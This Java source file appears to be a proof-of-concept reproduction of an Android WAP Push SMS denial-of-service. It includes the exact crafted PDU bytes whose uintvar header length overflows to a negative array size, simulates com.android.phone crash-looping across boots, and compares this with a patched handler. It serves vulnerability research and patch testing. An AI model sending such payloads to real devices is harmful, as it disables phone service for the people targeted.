import java.util.ArrayList;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;

public final class SodRepro {

    private static final byte[] WSP_PUSH = {
            0x01, 0x06,
            (byte) 0x88, (byte) 0x80, (byte) 0x80, (byte) 0x80, 0x00,
            (byte) 0xBE
    };

    private static final int RESULT_SMS_GENERIC_ERROR = 1;
    private static final int RESULT_SMS_HANDLED = 0;

    static final class WspTypeDecoder {

        private final byte[] mData;
        private final int mDataLength;
        private long mUnsigned32bit;

        WspTypeDecoder(byte[] data) {
            mData = data;
            mDataLength = data.length;
            mUnsigned32bit = 0;
        }

        boolean decodeUintvarInteger(int startIndex) {
            long value = 0;
            int index = startIndex;
            if (index >= mDataLength) {
                return false;
            }
            while (index < mDataLength) {
                int b = mData[index++] & 0xFF;
                value = (value << 7) | (b & 0x7F);
                if ((b & 0x80) == 0) {
                    mUnsigned32bit = value;
                    return true;
                }
            }
            return false;
        }

        long getValue32() {
            return mUnsigned32bit;
        }
    }

    static int decodeVulnerable(byte[] pdu) {
        WspTypeDecoder pduDecoder = new WspTypeDecoder(pdu);
        if (!pduDecoder.decodeUintvarInteger(2)) {
            return RESULT_SMS_GENERIC_ERROR;
        }
        int headerLength = (int) pduDecoder.getValue32();
        byte[] header = new byte[headerLength];
        return header.length > 0 ? RESULT_SMS_HANDLED : RESULT_SMS_HANDLED;
    }

    static int decodePatched(byte[] pdu) {
        try {
            return decodeVulnerable(pdu);
        } catch (RuntimeException e) {
            System.out.println("  contained " + e.getClass().getName() + ": " + e.getMessage());
            return RESULT_SMS_GENERIC_ERROR;
        }
    }

    static final class RawTable {

        private final Map<Integer, byte[]> rows = new LinkedHashMap<>();
        private final List<Integer> markedDeleted = new ArrayList<>();

        void insert(int seq, byte[] pdu) {
            rows.put(seq, pdu);
        }

        List<Integer> pending() {
            List<Integer> out = new ArrayList<>();
            for (Integer k : rows.keySet()) {
                if (!markedDeleted.contains(k)) {
                    out.add(k);
                }
            }
            return out;
        }

        void markDeleted(int seq) {
            markedDeleted.add(seq);
        }

        byte[] get(int seq) {
            return rows.get(seq);
        }
    }

    static int runHandlerCycle(RawTable table, boolean patched) {
        int processed = 0;
        for (int seq : table.pending()) {
            try {
                byte[] pdu = table.get(seq);
                int result = patched ? decodePatched(pdu) : decodeVulnerable(pdu);
                if (result == RESULT_SMS_HANDLED || patched) {
                    table.markDeleted(seq);
                }
                processed++;
            } catch (RuntimeException e) {
                System.out.println("  crash " + e.getClass().getSimpleName() + ": " + e.getMessage());
                return processed;
            }
        }
        return processed;
    }

    public static void main(String[] args) {
        System.out.println("payload   " + hex(WSP_PUSH));
        System.out.println("header    " + describe());

        System.out.println();
        System.out.println("decode.vulnerable");
        try {
            decodeVulnerable(WSP_PUSH);
            System.out.println("  no exception");
        } catch (RuntimeException e) {
            System.out.println("  FATAL EXCEPTION: main");
            System.out.println("  Process: com.android.phone");
            System.out.println("  " + e.getClass().getName() + ": " + e.getMessage());
            System.out.println("      at SodRepro.decodeVulnerable(SodRepro.java:"
                    + e.getStackTrace()[0].getLineNumber() + ")");
            System.out.println("      at com.android.internal.telephony.WapPushOverSms.dispatchWapPdu");
            System.out.println("      at com.android.internal.telephony.InboundSmsHandler.processMessagePart");
        }

        System.out.println();
        System.out.println("decode.patched");
        int r = decodePatched(WSP_PUSH);
        System.out.println("  result " + r + " process alive");

        System.out.println();
        System.out.println("queue.vulnerable");
        RawTable t1 = new RawTable();
        t1.insert(1, WSP_PUSH);
        for (int boot = 1; boot <= 3; boot++) {
            int n = runHandlerCycle(t1, false);
            System.out.println("  boot " + boot + " pending " + t1.pending().size() + " handled " + n);
        }

        System.out.println();
        System.out.println("queue.patched");
        RawTable t2 = new RawTable();
        t2.insert(1, WSP_PUSH);
        for (int boot = 1; boot <= 3; boot++) {
            int n = runHandlerCycle(t2, true);
            System.out.println("  boot " + boot + " pending " + t2.pending().size() + " handled " + n);
        }

        System.out.println();
        System.out.println("boundary");
        long[] cases = {0L, 0x7FL, 0x80L, 0x7FFFFFFFL, 0x80000000L, 0xFFFFFFFFL};
        for (long v : cases) {
            byte[] pdu = build(v);
            String outcome;
            try {
                decodeVulnerable(pdu);
                outcome = "ok";
            } catch (NegativeArraySizeException e) {
                outcome = "NegativeArraySizeException " + e.getMessage();
            } catch (OutOfMemoryError e) {
                outcome = "OutOfMemoryError";
            }
            System.out.printf("  0x%08X  %s%n", v, outcome);
        }
    }

    private static String describe() {
        int raw = 0;
        int i = 2;
        while (i < WSP_PUSH.length) {
            int b = WSP_PUSH[i++] & 0xFF;
            raw = (raw << 7) | (b & 0x7F);
            if ((b & 0x80) == 0) {
                break;
            }
        }
        return String.format("0x%08X unsigned %d signed %d", raw, raw & 0xFFFFFFFFL, (int) raw);
    }

    private static byte[] build(long headerLength) {
        List<Byte> groups = new ArrayList<>();
        long v = headerLength;
        if (v == 0) {
            groups.add((byte) 0);
        } else {
            while (v != 0) {
                groups.add(0, (byte) (v & 0x7F));
                v >>>= 7;
            }
        }
        byte[] out = new byte[2 + groups.size() + 1];
        out[0] = 0x01;
        out[1] = 0x06;
        for (int i = 0; i < groups.size(); i++) {
            byte g = groups.get(i);
            out[2 + i] = (i == groups.size() - 1) ? g : (byte) (g | 0x80);
        }
        out[out.length - 1] = (byte) 0xBE;
        return out;
    }

    private static String hex(byte[] b) {
        StringBuilder sb = new StringBuilder();
        for (byte x : b) {
            if (sb.length() > 0) {
                sb.append(' ');
            }
            sb.append(String.format("%02X", x));
        }
        return sb.toString();
    }
}
